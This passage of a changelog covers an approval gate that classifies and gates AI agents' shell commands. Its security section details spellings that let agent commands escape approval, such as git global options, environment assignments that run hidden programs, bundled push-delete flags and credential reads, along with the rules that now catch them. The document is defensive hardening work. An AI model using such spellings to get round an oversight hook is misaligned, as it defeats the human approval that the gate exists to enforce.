  template runs on its own. The extractor reads the flag at each propose site
  (a literal or module constant; no keyword is false; any other spelling is
  unread and fails closed), and the check holds the entry's flag to the code's.
  The For Kicks entry is unchanged here: it takes the flag in the overlay PR
  that lands the card. A core without the flag refuses it (`usage`), which the
  check reads as a refused propose.

### Changed

- **`approval policy amend --as agent:<id>` no longer loses a stop request
  sent during its proposal (APRV-479, #699).** A SIGINT, SIGTERM or SIGHUP that
  landed while the `policy.proposed` append held the log lock was held by the
  lock's guard and then dropped when the attestation wait began, so the verb
  slept out its whole `--wait` (15 minutes by default). The verb now turns the
  event loop once after that append, so the process dies of the signal there,
  with the lock released and the record whole, and the wait sleeps on a timer,
  so a signal at any later point ends it at once. What the verb writes, prints
  and exits with is unchanged.
- **Conformance `vectors_version`, set once at the release cut (lead ruling
  L62887).** By `conformance/README.md`'s rule (a new vector is a minor bump,
  a changed expectation a major one): `command-class` 2.0.0 (from 1.12.0;
  0.4.8 shipped 1.9.0), a major because three expectations 0.4.8 released
  moved to the stricter answer in #686: `prose-opening-with-a-protected-path-under-cp`,
  `cp-dot-slash-glob-is-unmoved` and `a-deeper-match-than-the-head-is-unmoved`
  (#686's entry above names the first two; in the third, a `cp` onto
  `.github/workflows/sub dir/APPROVAL.md` also names `policy.edit` on the
  landing `.../APPROVAL.md/a.md`). Its seventy-eight new vectors, net (354
  to 432), came from #676 (sixteen), #677 (five), #680 (seven), #688 (ten),
  #690 (three), #700 (three; #686 replaced two of them), #686 (four), #701
  (four), #695 (five), #706 (one) and #709 (twenty-two). `refusal-unions`
  32.0.0 (from 31.0.0), a major because a pinned union grew: `hook_deny_codes`
  gained `hook-deadline` (#693).
  `policy-resolution` 5.1.0 (from 5.0.0), a minor: six new vectors for
  `files.write.guarded` (#695), no expectation moved, and the `algorithm` line
  is unchanged. The regeneration moved only the three version fields and their
  three manifest hashes.

### Tests

- **Tests that went red under load or on another runner now wait on events
  and measure against their own runner (#694, #697, #698, #702, #703,
  #705, #707).** A cost test's CPU bound follows the runner it is measured on; the
  real-clock deadline read is sized by search; the lock-reclaim, `policy
  amend` signal and slow-pipe follow tests wait on events, not on a clock;
  the ZZZ mock closes each connection; and the two walked-once cost cases
  give every word its own name and read the median of back-to-back pairs,
  with their bounds unchanged. Tests only, with one doc comment in
  `src/core/log.ts` reworded to say what the lock wait does; the runtime is
  unchanged. The zsh clobber paragraph above was reworded to match the code
  (#704, words only).

## 0.4.8 — 2026-11-20

0.4.8 carries everything merged since 0.4.7. On Telegram, a new request's
approval card goes out as soon as the request is in the log, while the polling
listener's `getUpdates` is still held, instead of after the poll returns
(APRV-534, #672), and the listener says so in its poll body to a relay that is
not the Bot API (APRV-535, #673). For Claude Code, an opt-in policy key,
`defaults.unclassified_command: abstain`, lets the harness's own permission
flow decide a narrow, fail-closed set of Bash calls that no built-in rule
covers (#670). **With the key absent, which is the default, the hook's
verdicts are 0.4.7's.** A request to `https://api.telegram.org` is byte for
byte 0.4.7's, and webhook mode is unchanged. `SPEC.md`, `APPROVAL.md` and
`conformance/` are unchanged since 0.4.7. **Rollout note:** a core older than
0.4.8 refuses the `unclassified_command` key (the schema's `defaults` admits
no unknown key) and fails the whole policy closed, so a policy gains the key
only after every core that reads it runs 0.4.8.

### Changed

- **The polling listener sends a new request's card during a held long poll
  (APB-12, APRV-534, #672).** Before, a request appended while `getUpdates`
  was held waited for the poll to return before its card was sent. Now the
  listener behind `channel telegram listen` and `approval up` wakes its
  existing verified-log dispatch when the log changes, through a file watcher
  with a one-second stat fallback for missed notifications. A wake is only a
  latency hint: every card is still derived from the verified log, and an
  unchanged log never retries a send. Dispatch passes and received update
  batches share one FIFO queue of finite work, so a tap that arrives before
  its card's delivery nonce is registered waits for it, and sustained appends
  cannot starve the next `getUpdates`. A dispatch exception after startup
  prints one fixed diagnostic (no exception text), and the listener keeps
  receiving taps and retries on the next wake or poll; a startup failure is
  fatal, as before. Stop drains the active pass before the final statistics,
  and an update batch a stop skipped is not acknowledged, so Telegram can
  redeliver it. Delivery pacing and the payload, identity and authorization
  checks are unchanged, and so are direct polling and webhook mode.

### Added

- **`defaults.unclassified_command: deny | abstain` for the Claude Code hook
  (F-12, #670).** Absent or `deny` is 0.4.7's behaviour: a Bash command with a
  segment no built-in rule covers is denied `hook-unclassified`. Under an
  attested `abstain`, such a call gets no verdict (empty stdout, exit 0,
  nothing appended, and its PostToolUse half is silent), and Claude Code's own
  permission flow decides it. The verdict is still never "ask". The abstain
  is fail-closed: it applies only when every other segment is a read that
  resolves `autonomous`, no segment changes directory, no word of the no-rule
  segment looks like a path or carries `$`, `=` or `:`, no word names a
  protected file or a credential in any letter case, no later word read as a
  command is one a rule covers (`command npm publish`, `uv run npm publish`),
  the command words are lower-case ASCII, no rule lists the binary, the
  command word does not name an agent harness or an alias of one
  (`^(claude|codex|hermes|cursor|muse|grok)([-_].*)?$`), the loop floor is not
  tripped, and the policy bytes read once are the attested bytes. Anything
  else is the deny. `opaque` and `unparseable` commands, command
  substitutions, an open window, every other harness and `approval hook
  classify` keep 0.4.7's answers, and an unattested policy carrying the key is
  refused `hook-gate-refused:policy-not-attested`. `schema/policy.schema.json`
  gains the key; `docs/claude-code-hook.md` lists the rule and its known
  limits (a bare word naming a symlink, shell aliases, functions and
  `autocd`).

- **The polling listener says, in its `getUpdates` body, that it sends cards
  during the poll (APRV-535, #673).** Since APRV-534 a new request's card goes
  out while the listener's poll is still held. Against any `--api-base` other than
  the Bot API, the body of each `getUpdates` from `channel telegram listen` and
  `approval up` now carries one more field, `"sends_during_poll": true`, so a
  relay can hold that box's poll longer. The field name is exported as
  `TELEGRAM_SENDS_DURING_POLL_FIELD`. A request to `https://api.telegram.org` is
  byte for byte what it was, `--once` sends no field, and
  `--no-sends-during-poll` leaves it out. With no relay that reads it, nothing
  changes.

### Tests

- **The sandbox probe accepts `ENETUNREACH` as the deny inside a Linux
  network namespace (#671).** On `bwrap`/`unshare` the egress test now
  requires `ENETUNREACH` within its millisecond bound, while macOS Seatbelt
  still requires `EPERM`; each mechanism accepts only its own errno. Tests
  only; the probe script and the runtime are unchanged.

### Site

- **The weekly agent-hours figure is refreshed (2026-10-25, 2026-11-16;
  #669, #674)** in `metrics/agent-hours.json`. The runtime is unchanged.

## 0.4.7 — 2026-10-21

0.4.7 carries everything merged since 0.4.6. It ends EDGEOS-BLOCK: from the
19 October rolls, every EdgeOS skill recipe on a resident box was denied,
because 0.4.6 read curl's header and `--url` values as reads of the Hermes
home (where the box's terminal runs) and classed them `account.credential`,
and its `fetch-output-unknown` refusal told the agent nothing it could act on.
Under "Fixed", those curl and wget values are judged as what they are; every
verdict that moves, moves from `account.credential` to the class the command
had without it, and nothing moves stricter. Under "Changed", the
`fetch-output-unknown` refusal names its remedy. Under "Added", a
consumer-corpus check runs the overlay's shipped recipes through this core on
every change, and the study switch (`APPROVAL_STUDY_MODE=1`) adds an operator
withdraw and a "Looks wrong" button. **With the switch off, which is the
default and every box today, the study changes change nothing:** no card row,
no verb, no verdict. Upgrade every resident box; the order is in
`docs/releases/0.4.7.md`.

### Changed

- **The `fetch-output-unknown` refusal names its remedy (EDGEOS-BLOCK).** Core
  0.4.6 (APRV-511) classes a curl or wget word that starts with `$` in an option
  slot `policy.core` by rule `fetch-output-unknown`: a quoted
  `"${EDGEOS_API_BASE:-https://…}/events"` is one argv word, but the variable
  could hold `-o <organ path>`, so the download's output cannot be known. The
  overlay's template reserves `policy.core` to humans, so from the 19 October
  rolls every EdgeOS skill recipe was denied outright with
  `hook-class-human-only` and Hermes reported `plugin_block` (EDGEOS-BLOCK).
  The rule stays exactly as it was. When it fires for that cause, the
  human-only refusal now ends with one fixed line telling the agent to pass the
  URL as the value of `--url` (`curl --url "$VAR/..."`), and to use
  `curl --url` in place of wget, which has no equivalent. The class, the rule,
  the refusal code and every other cause's text (an unknown option, `-K` or
  another config source, an ambiguous prefix, an output a variable decides)
  are byte for byte 0.4.6's, and `argvWordUnknowable` and `fetchOutputs` are
  unchanged. **Convention for agent-facing recipes:** a curl recipe whose URL
  starts with a variable passes it with `--url` (the overlay's EdgeOS skill
  does since agentvillage #427), and a wget recipe of that shape is written as
  curl.

### Added

- **A consumer-corpus release check: the overlay's shipped recipes through this
  core (EDGEOS-BLOCK).** The 0.4.6 rule was right, and nobody had run the
  fleet's own recipes through it before the tag. `scripts/overlay-recipes/
  corpus.json` is a pinned snapshot of every shell recipe the overlay
  (Edge-City/agentvillage) ships to agents, extracted the way the overlay's own
  EDGEOS-BLOCK test extracts them, with the overlay sha it came from and the
  overlay's template policy block. `scripts/overlay-recipes-check.mjs` runs
  each through `classifyForHook` as built and fails when one resolves to a
  human-only class under that template, unless
  `scripts/overlay-recipes/allowlist.json` lists it with a reason; a stale
  allowlist entry fails too. The new CI job `overlay-recipes` runs it on every
  change and the `ci` aggregator requires it. `scripts/overlay-recipes-extract.mjs`
  refreshes the snapshot at a new overlay sha. Against the pre-#427 overlay the
  check fails on all eleven EdgeOS recipes; at the pinned sha it passes with
  one allowlisted recipe (`skills/agent-plaza/SKILL.md`, `--root "$HERMES_HOME"`,
  an open decision).

- **Study mode: an operator withdraw and a "Looks wrong" button, behind
  `APPROVAL_STUDY_MODE=1` (LOKI-GATE G1/G2, APRV-527, APRV-528).** Both are off
  unless the process is launched with `APPROVAL_STUDY_MODE` exactly `1`; the
  switch is read from the environment only, never from a policy, so nothing an
  agent proposes can turn it on. With it on, `approval study withdraw` lets a
  hosted study operator DENY one request that is still pending, before it can
  run. It never grants, alters or reopens a decision: it is the gate's own
  reject, under `human:study-team` on channel `study`, and its record carries
  `payload.study {reason: "study_withdrawn", operator, ref}`, with `operator`
  an 8-hex pseudonymous id and `ref` the replay key, so a retry appends
  nothing. A request that is no longer pending refuses `not-pending`, and the
  attempt goes on the record as one `audit.decision_refused`. The verb is
  human-only, so neither `approval serve` nor the MCP server publishes it, and
  it has left the agent guide. With the switch on, the Telegram card also
  carries a "Looks wrong" button: the approver's ordinary reject, flagged
  `payload.study {reason: "looks_wrong"}`. It is absent from policy
  attestation prompts. No enforcement path reads `payload.study`, and a reader
  that ignores it reads an ordinary rejection. New refusal union
  `study_withdraw_refusal_codes` (`study-mode-off`, `not-pending`,
  `action-ref-ambiguous`) and channel refusal `study-reason-not-channel`.
  SPEC.md §8 "The study record" and the §11.2 registry rows are amended and
  attested (seq 84050). Conformance: `refusal-unions` and `schema-validation`
  carry the new vectors.

### Fixed

- **EDGEOS-BLOCK: curl's `--url` and literal `-H` values are not credential
  file reads (APRV-533).** Every resident box runs its terminal in
  `$HERMES_HOME` (terminal.cwd), which holds credential material. 0.4.6's
  credential disk pass (`credential-path-resolved`) and the Hermes pass read
  curl's header value `"Authorization: Bearer $EDGEOS_API_KEY"`, and its
  `--url "${EDGEOS_API_BASE:-https://…}/events/…"`, as reads of that
  directory, so every skills/edgeos recipe took `account.credential` there,
  which the overlay template reserves to humans (exit 2), while the same
  command from `$HOME` was `network.call`. curl opens a file for those two
  options only as `-H @FILE` and `--url @FILE` (8.13+), so the disk passes
  now skip a `-H`/`--header` or `--url` value (and wget's `--header`) that
  opens with neither `@` nor a character the shell may still expand, and judge
  a `--url` value opening with `$` as the path an `@` or `file:` expansion of
  it would read. `-H @.env`, `-H "$X"`, `-H @"$F"`, `--url @.env`,
  `--url "$U"`, `-K`, `-d`, `--data*`, `-F`, `-T`, `-o`, cookies, certificates,
  `--netrc-file`, a `-sH` cluster and every word after `--` are judged as
  before, and the pure classifier's text rule is unchanged. Only verdicts of
  curl and wget commands move, all from `account.credential` to the class the
  command had without it.

### Site

- **A GitHub stars chip in the landing page hero (APRV-529).** It links to
  the repository, ships with a committed count and refreshes it in the browser
  from the public GitHub API at most once an hour (cached in `localStorage`,
  no token, `credentials: 'omit'`). The heading does not move, and the chip is
  hidden in print. The runtime is unchanged.
- **The weekly agent-hours figure is refreshed (2026-10-18)** in
  `metrics/agent-hours.json`.

## 0.4.6 — 2026-10-18

0.4.6 carries everything merged since 0.4.5. It closes the classifier holes
listed under "Holes in 0.4.5" below (git push delete spellings, git globals
that take a value, environment assignments in front of git, credential reads
in six spellings, quoted assignment names, and writes into the Hermes home's
other organs), and every verdict those changes move, moves stricter. It adds
`exec.code`, a custody-gated class for opaque agent code. `exec.code` is opt-in
and off by default: a policy that never names `exec.code` keeps every refusal
byte for byte, and nothing new blocks an agent's code runs. And it puts the
Telegram reminder, stale summary, digest, `/queue` and card headings in plain
words. Upgrade every install that relies on the hook for enforcement, in the
order under "Upgrade order" at the end of this section. **Rollout note:** a
core older than 0.4.6 refuses the `exec` key and fails the whole policy closed,
so a policy gains an `exec` block only after every core that reads it runs
0.4.6.

### Added

- **`exec.code`, a custody-gated class for opaque agent code (APRV-510).**
  `python3 -c`, `python -c`, `node -e`/`--eval`, `bun -e`/`--eval`,
  `deno eval`, `perl -e`/`-E`, `ruby -e`, and `python`/`python3`/`bun` running a
  file that is not a skill script were refused before policy on every harness, and
  Hermes `execute_code` with them. A new policy block opens them key by key:
  `exec.code.custody: attested` (the operator's statement that credential custody
  is in place) classifies the shell forms `exec.code`, resolved like any class;
  `exec.code.execute_code: hooked` beside it opens Hermes `execute_code`. A record
  binds the program's SHA-256 and length and the command line's SHA-256, never the
  program text, and says the program existed rather than what it did. A policy
  that never names `exec.code` keeps every refusal byte for byte; one that names it
  without custody refuses the new `hook-exec-code-custody-unattested`; a file
  program the hook cannot read, or cannot place by the kernel's reading (a path
with `..`, a symlinked directory, a program that is not the line's sole segment,
no stated working directory), refuses the new `hook-exec-code-unreadable`. `bash
  -c`, `sh -c`, `eval`, pipes into an interpreter, stdin and a program inside a
subshell stay refused, the open
  window does not reach the class, and Codex stays closed. **Rollout order:** a
  core without this release refuses the `exec` key and fails the whole policy
  closed, so a tenant gets the block only after its pinned core carries it. New
  conformance suite `hook-exec-code` 1.0.0; `refusal-unions` 29.0.0;
  `schema-validation` 3.4.0. SPEC.md §5.2, §7 and §11.2 amended, pending sign-off.

### Security

**Holes in 0.4.5 that this release closes.** Each one let a command run below
the class it should have had. Upgrade every install that relies on the hook
for enforcement.

- A `git push` that deleted a remote branch classified as a plain push when
  the delete flag was bundled or abbreviated, so `vcs.ref.delete` was never
  asked. Under this repository's policy that made `git push -ud origin lane`
  autonomous and `git push --del origin main` supervised-retro (it proceeds)
  (APRV-517).
- A git global option that takes a value made its value the subcommand, so
  `git -C status push --force origin main` was `read.shell` (APRV-520).
- An environment assignment in front of git hid the program git runs, so
  `GIT_PAGER=<cmd> git log` ran `<cmd>` as `read.shell` (APRV-521).
- Six classes of spelling read a credential file below `account.credential`,
  git's reading verbs among them (APRV-522).
- An assignment-shaped word with a quoted or escaped name was read past as an
  assignment, so the classifier judged a different program from the one bash
  runs (APRV-523).
- On an Agent Village box a write into `$HERMES_HOME/hermes-agent/`,
  `$HERMES_HOME/plugins/` or onto `$HERMES_HOME/.op.env` was
  `files.write.workspace`, autonomous under the village template (APRV-511,
  under "The Hermes home's other organs" below).

APRV-524 closes a gap that APRV-511's substitution sentinel opened on main
after 0.4.5; no release carried it. The entries below give the detail.

- **A credential read whose last path component is a command substitution is
  `account.credential` on every adapter (APRV-524).** Since APRV-511 a
  substitution stays in its word as an unexpanded sentinel, and the credential
  pass that every adapter runs judged such a word by its text alone, so a git
  reader (show, a no-index diff or grep, a patch log) of a Hermes credential
  file named through a substitution was an autonomous read on Claude Code,
  Cursor, Grok, the Codex bridge and Muse without a per-call directory, where
  the release before APRV-511 refused it. Only Hermes, and Muse with a
  `workdir`, judged the word again. The credential pass, which every adapter
  runs, now judges it too: an unresolved read word is a credential read when
  its text could name one, when its literal prefix lands somewhere that makes
  it one, or when its last component is the unresolved one under a home, a
  profile home, the install's directory, an approval home or any directory
  that holds credentials. A word holding a substitution is also judged with
  the substitution empty, as the release before APRV-511 read it, so a
  recursive reader (git, `grep -r`, rg, tar, a directory copy) of a
  substitution in a middle component, glued to a credential directory's name,
  or after a glob that matches one on disk is refused again as well. The same
  judgement covers a home spelled as a variable the hook process does not
  have set, which before APRV-511 a git reader also could not pass. It only
  adds the class. A single-file read of such a word now answers the same on
  every adapter, as it already did on Hermes; Hermes and Muse with a `workdir`
  still also refuse every recursive read of an unresolved word, which the
  other adapters do not. Ordinary directories are unaffected.
- **Credential reads are judged on every path (APRV-522).** Six classes of
  spelling let a command read a credential file below `account.credential`,
  on 0.4.5 and older (the APRV-639 credential-asymmetry refutation). (M2) git
  was exempt from the credential rule as a write-only binary, so its reading
  verbs (diff and grep without an index, log and show with a patch or a
  `<rev>:<path>`) printed the file as `read.shell`; now only the path-writing
  verbs keep the exemption, and only when the verb is read past the globals
  and every option is on that verb's closed allow-list (an abbreviated long
  option, a bundled short flag or an unknown flag makes git a reader). (M3) The
  credential rows now resolve `..`, `.` and `//` and fold case, in the shell and
  in the read tools; a `..` spelling through the log directory keeps
  `log.mutate`. (M4) The Claude Code hook and `hook classify` gain the disk pass
  the Hermes hook had: every path a segment reads is landed through earlier
  `cd`s, symlinks (lexical and physical `..`), globs, brace lists, `~`,
  `$HOME`, `$HERMES_HOME`, `$PWD` and `${VAR:-default}`, inside every `$(…)`
  and inside the script of every login-shell wrapper the classifier unwraps,
  and judged by the credential rule (`credential-path-resolved`). A directory
  handed to a recursive reader (the grep family, `rg`, `ag`, `ack`, `find`,
  `tar`, `zip`, `du`, `tree`, a directory copier, and now git and `diff`) is
  judged as a directory read; a recursive search (`tar` and `zip` aside) and
  `git grep` also read the working directory, whether or not they name a path;
  a one-operand link or copy reads its only operand. In the Claude Code arm
  the pass judges from the hook process's directory and from the envelope's
  `cwd`. (M5) The same pass judges a reader whose segment also writes, and a
  reader inside `$(…)`, which the Hermes pass skipped. (M6) A file named inside
  a reader's own option (`--name=FILE`, an attached short value, curl's `@FILE`
  forms) is judged as a read. (S2) A `<` target, and a read inside `$(…)`, take
  the read scope a positional target takes. No credential location was added.

  Where the hook cannot know where a read lands, the read is
  `account.credential` (fail closed). After a `cd` it cannot resolve, every
  later relative read is a credential read, an unexpandable `$` in the word
  included. A `cd` is unresolvable when its operand is a variable, `-`, a glob,
  a brace list or an unexpanded tilde prefix; when it carries an assignment
  prefix (`CDPATH=`, `HOME=`, any other); when it carries an option other than
  `-L`, `-P`, `-e`, `-q` or `-s`, two or more operands (zsh's substitution
  form), or an operand that is empty or opens with `-` or `+` (zsh's stack
  forms, and `cd -- -x`, which was read as a bare `cd`). `popd` is always
  unresolvable. A relative operand that does not open with `./` or `../` may
  be found through a `CDPATH` the hook cannot see; the hook then also judges
  each later relative word as `<unknown directory>/<operand>/<word>`, and it is
  a credential read only when that path could name credential material or a
  gate home: the operand carries a credential name (`keys`, `vault*`, `env*`,
  `.env*`, `auth.json`), the joined path matches a credential row with the
  unknown directory taken as a home, the word reaches `.env*` or `auth.json`
  directly below the operand's directory (which may be a profile home of any
  name), or the path ends in `.approval`, `.hermes`, the configured Hermes
  home's name or `profiles/<name>`. **The remaining cost of that rule:** after
  such a `cd`, a recursive reader (the grep family, `rg`, `find`, `tar`, a
  copier such as `cp`, git or `diff` with a path or message word), a word
  holding `..` and a `**` glob are credential reads. `cd src && npm test` keeps
  its normal class. `$OLDPWD` and the directory stack (`$DIRSTACK`,
  `$dirstack`) fail closed as `~-` does; a logical `cd ..` is judged against
  the directory as spelled as well as its symlink's target; a recursive `**`
  glob judges the directory it starts from; and a backslash, a separator only
  on Windows, is no longer split on in the kernel's reading. A word opening
  with `~+`, `~-` or `~name`, a brace list past 64 words, nesting of `$(…)` or
  shell scripts past 8 levels, and a known shell handed an inline script in a
  shape the classifier does not unwrap are credential reads too.

  Still out of reach, stated so nobody assumes otherwise: a path held in a
  variable, or produced by a substitution's output, is judged by its text alone
  (an absolute one always, a relative one unless the directory is unknown); a
  recursive search of an ANCESTOR of a credential directory; a Claude Code
  Bash directory that is neither the hook process's nor the envelope's `cwd`;
  in the Hermes hook's WRITE judgement, a relative `cd` steered by an inherited
  `CDPATH` (its reads are judged as above); after such a `cd`, a symlink inside
  the unknown directory, a `CDPATH` entry that itself lies inside a credential
  subtree, and a user's `cdable_vars` option or a `cd` function from a profile.

- **`git push` is read through git 2.50's own option grammar (APRV-517).** The
  `git-push` row matched flags by exact spelling (`--delete`, `-d`, `--force`,
  `-f`), and git accepts more than that. Short bundles carrying `d` (`-ud`,
  `-du`, `-fd`, `-dn`, `-do x`) and every unique prefix of `--delete` (`--de`,
  `--del`, `--dele`, `--delet`) are now the deletion they spell:
  `vcs.ref.delete` with the refs bound, or `vcs.history.rewrite` when the same
  bundle forces. `--prune` in any unique prefix, which removes the remote refs
  a refspec pattern no longer matches, is `vcs.ref.delete` (rule
  `git-push-prune`, nothing bound). The same walk reads the force and tag
  spellings (`-uf`, `--force-w`, `--m` for `--mirror`, `--ta`, `--fol`) and
  `--all` / `--branches` (the trunk among them, so `vcs.push.main`). A
  value-taking option consumes its value (`-o x`, `--repo x`), and a global
  option in front of `push` no longer shifts the positionals: `git --no-pager
  push origin` was `vcs.push.branch` and is now the implicit trunk push it is.
- **What the grammar cannot walk is refused or read as the strictest push.**
  An option git does not know, an ambiguous abbreviation (`--d`, `--forc`,
  `--v`), a value where none is taken, a missing value, or a global option the
  classifier does not read past (`git --version push`) is `opaque`; git refuses
  each of these itself. `--exec` / `--receive-pack` name the program git runs
  for the far side, which runs on this machine for a local remote, and are
  `opaque` too. A word the shell may expand (`$B`, `"$B"`, a `$(…)`, a glob, a
  brace expansion), and an assignment or global option that steers git's
  configuration (`GIT_*=`, `HOME=`, `XDG_CONFIG_HOME=`, `--git-dir=`,
  `--work-tree=`, `--config-env=`), are `vcs.history.rewrite` (rule
  `git-push-unreadable`), because any of them can hold `-d`, `:main` or
  `+main`; `git --exec-path=… push` is `opaque`. This moves `git push origin $BRANCH` from `vcs.push.main` and `git
  push origin --delete $BRANCH` from `vcs.ref.delete` to that class: write the
  ref name out.
- **Every verdict that moved, moved stricter.** The old word scan stays as a
  floor under the grammar reading, so no spelling classifies looser than it
  did. Over a generated corpus of 29,215 `git push` command lines, 15,207
  classes moved and none moved looser, under the class order and under this
  repository's APPROVAL.md alike. A real-git differential runs 5,480 admitted
  argvs against a bare local remote on git 2.50.1 and finds every deletion,
  forced update, tag change and trunk update classified at least that
  strictly.
- Conformance: `command-class` 1.8.0, twelve new `push-*` vectors; no existing
  expectation moved.
- **A git global option that takes a value no longer moves the subcommand
  (APRV-520).** The classifier reads a git subcommand as the first positional
  after `git`. A global option that consumes the next word (`-C <path>`, `-c
  <name>=<value>`, `--config-env`, `--git-dir`, `--work-tree`, `--namespace`,
  `--super-prefix`, `--attr-source`, `--shallow-file`) made that first
  positional the option's value. So `git -C status push --force origin main`, a
  force push, classified `read.shell` and ran unattended, and `git -C commit
  reset --hard` classified as a plain commit. This is on 0.4.5. Now every
  value-taking global, in its separate or `=`-joined spelling
  (`--exec-path=<path>` included), leaves the segment `unclassified`, and the
  hook refuses it. So does any flag in global position that the classifier does
  not know (`-Cdir`, `--`, `-$X`). The zero-value globals (`--no-pager`, `-p`,
  `-P`, `--bare`, `--no-optional-locks` and the rest of git 2.50's table) are
  skipped as before. Options after the subcommand are unchanged (`git commit -C
  HEAD`, `git grep -C 3`). Stricter only: a differential against main's
  classifier (98d12562) over 2,150,475 generated git lines moved 997,840 from an
  answer to `unclassified` and loosened or reclassified none. Cost: `git
  --git-dir=.git status` and the other `=`-joined spellings, which used to
  classify as their subcommand, now need `cd` or a person.
- **An environment assignment in front of git no longer hides what git runs
  (APRV-521).** The classifier skipped every `NAME=value` word in front of the
  binary and classified `git` by its subcommand alone. Most of git(1)'s
  ENVIRONMENT section runs a program (`GIT_PAGER`, `GIT_EDITOR`,
  `GIT_SEQUENCE_EDITOR`, `GIT_SSH`, `GIT_SSH_COMMAND`, `GIT_ASKPASS`,
  `GIT_EXTERNAL_DIFF`), repoints the repository (`GIT_DIR`, `GIT_WORK_TREE`,
  `GIT_INDEX_FILE`, `GIT_OBJECT_DIRECTORY`, `GIT_NAMESPACE`, ...), redirects the
  configuration (`GIT_CONFIG_GLOBAL`, `GIT_CONFIG_COUNT` with
  `GIT_CONFIG_KEY_<n>`/`GIT_CONFIG_VALUE_<n>`, `GIT_CONFIG_PARAMETERS`, `HOME`,
  `XDG_CONFIG_HOME`), moves the helper directory (`GIT_EXEC_PATH`) or writes a
  file (`GIT_TRACE*=<path>`). So `GIT_PAGER=<cmd> git log` ran `<cmd>` as an
  autonomous `read.shell`. This is on 0.4.5. Now a git segment with any
  assignment in front of it is `unclassified`, and the hook refuses it, unless
  every assignment is on a closed list that can only remove a program or swap
  it for a no-op: `GIT_TERMINAL_PROMPT=0`, `GIT_PAGER=cat`, `PAGER=cat`,
  `GIT_EDITOR=true`, `GIT_EDITOR=:`, `EDITOR=true`, `EDITOR=:`, `VISUAL=true`,
  `VISUAL=:` (exact words), and `LANG`, `LC_*` or `TZ` with a plain locale or
  zone name. A variable git or the programs it starts read, set by the line's
  own shell (a bare `GIT_PAGER=x;`, `export`, `declare -x`, `printf -v`,
  `${NAME:=x}`), makes every git segment on the line `unclassified` too, and a
  bare assignment of one is refused on its own as the bare `PATH=` already
  was. `env`, `exec`, `command` and the other wrappers were already refused and
  still are. Stricter only: a differential against #651's head (f62dd57e) over
  21,868,560 generated lines moved 18,534,298 from an answer to `unclassified`
  and loosened or reclassified none. Cost: `FOO=1 git ...` and any other
  assignment off the list now needs a person.
  The assignment is read in every spelling bash accepts (review-b M1). The
  append operator (`NAME+=value`) and a subscripted name (`NAME[i]=value`,
  `NAME[i]+=value`) used to stop the classifier's cursor, which took the word
  for the program and judged the real one as its argument; this was on 0.4.5
  too. Either spelling now leaves the segment `unclassified`, in front of git,
  in front of any other program, and on its own. A command word that opens
  like a subscripted assignment the tokenizer cannot read in full is refused
  the same way, and the compound array form (`NAME=(…)`) is `unparseable`. The
  line scan reads the same spellings, a subscripted `${NAME[i]:=x}`, and two
  more names (`GCONV_PATH`, `GNUPGHOME`). Stricter only: a depth-2 differential
  against main (2179e128), with those spellings added to its alphabet, moved
  272,300 of 1,533,105 generated lines to a refusal and loosened or
  reclassified none. Cost: `n+=1` and other append or array writes now need
  a person.
- **An assignment-shaped word whose name is quoted or escaped is the command
  bash runs (APRV-523).** bash decides whether a word in front of a command is
  an assignment on the word as written: the name, the `+` and the `=` must
  carry no quote or backslash, and the name no `$`, backtick or brace. A word
  that fails that test is the program bash runs, named by the whole word, and
  the next word is its first argument. The classifier applied the same grammar
  to the word after quote removal, so it read past such a word as an
  assignment and judged the next word as the program; the two disagreed about
  what runs. This was on main and 0.4.5, in front of every program, git
  included, and with every assignment spelling. The grammar is now read on
  the source spelling. A segment where the classifier's reading and bash's
  stop at different words is `unclassified` (the hook refuses it), on its own,
  after a real assignment, and inside a substitution; a protected redirect
  still answers first, as for the plain spelling. One path ran before that
  check (review-b S1). A login-shell wrapper, exactly a shell, an
  inline-script flag and a script, was unwrapped and answered with the
  script's class whenever the first word's last path segment named a shell.
  That held for an assignment-shaped first word with a quoted or escaped name
  and for a relative path, so the script's class was given to a program the
  agent can place. A word whose slash came from a parameter expansion, with a
  literal backslash before the shell name, took the same route (review-b
  S1-R): the classifier read the backslash as a path separator and saw no
  slash, while bash ran a path. The wrapper is now unwrapped only when its
  shell word is the system's, named as written: a bare name, or a path in
  `/bin`, `/usr/bin`, `/usr/local/bin`, `/sbin` or `/usr/sbin`, with no
  assignment shape, no backslash, and nothing the shell would still expand.
  Every other shell word keeps the wrapper opaque or `unclassified`. The
  same written-as-run test now gates the date, hostname and other shape rows
  (APRV-508), whose binary had the same backslash reading. The segment shapes the hook,
  the approval breakdown and the channels read now name the word bash runs as
  the binary. A quoted value, or a quoted subscript, keeps the word an
  assignment, unchanged. Stricter only: a depth-2 differential over
  2,421,383 generated lines (#652's git corpus, with the quoted and escaped
  spellings added to its alphabet, and a corpus of other programs) moved
  51,226 from an answer to `unclassified` against #652's head (3a9c33c3) and
  586,454 against main (2179e128, #652's moves included), and loosened or
  reclassified none. With login-shell wrappers, the backslash and expansion
  spellings, and shape-row binaries added to that corpus (2,423,915 lines),
  it moved 52,712 against main after #653 (7ab156eb), 1,242 against this
  change before the wrapper rule (e0cb9923, measured before the backslash
  rows were added) and 244 against the first wrapper rule (d6752ded), and
  loosened or reclassified none. Cost: none expected for the quoted name; an
  agent has no reason to quote the name of an assignment. A shell spelled by
  any other path (a relative one, or a Homebrew shell under `/opt`), or by a
  word with an expansion or a backslash in it, is no longer unwrapped, and
  its inline script needs a person; a shape-row binary spelled that way is
  `unclassified`.

### Changed

- **Telegram reminders, summaries, digests and `/queue` speak plainly (P-9).**
  A restart with stale requests now sends one reminder instead of two: the stale
  summary opens with the count of everything the restart re-sends and says
  whether older buttons still work, and the separate banner is skipped. The
  stale summary, the digest and `/queue` name each request by the agent's own
  summary and its age (or the agent's cost estimate), under "What your agent
  says (not checked)", and no longer show action keys, task ids, class tallies,
  grouping keys or text about hooks, retry grace and log events. The paced
  opening is a reminder that says whether older buttons still work, which
  matters behind a relay where they do not. The request card's headings read
  "Checked by approval.md", "Exactly what you are approving" and "What your
  agent says (not checked)", and the author id in that label (and in each
  claimed row's tag) is one line of at most 80 characters, so an id with a line
  break cannot draw a second heading. The card's action-key row and its canonical payload
  block are unchanged, the first because it is a required row and the second
  because `display_hash` binds it (SPEC.md §10.3), and so are decisions,
  buttons, grouping, pacing and retries. `/queue`'s header now names the oldest
  request correctly when the list is shown newest first.

### Channels and identity

- **The Telegram re-delivery banner speaks plainly.** Under `delivery: burst`,
  the message in front of a listener's first batch was three lines of system
  vocabulary (`LISTENER STARTED — re-sending N pending requests.`, a sentence
  about "live copies" and what still "decides", and one about the log being read
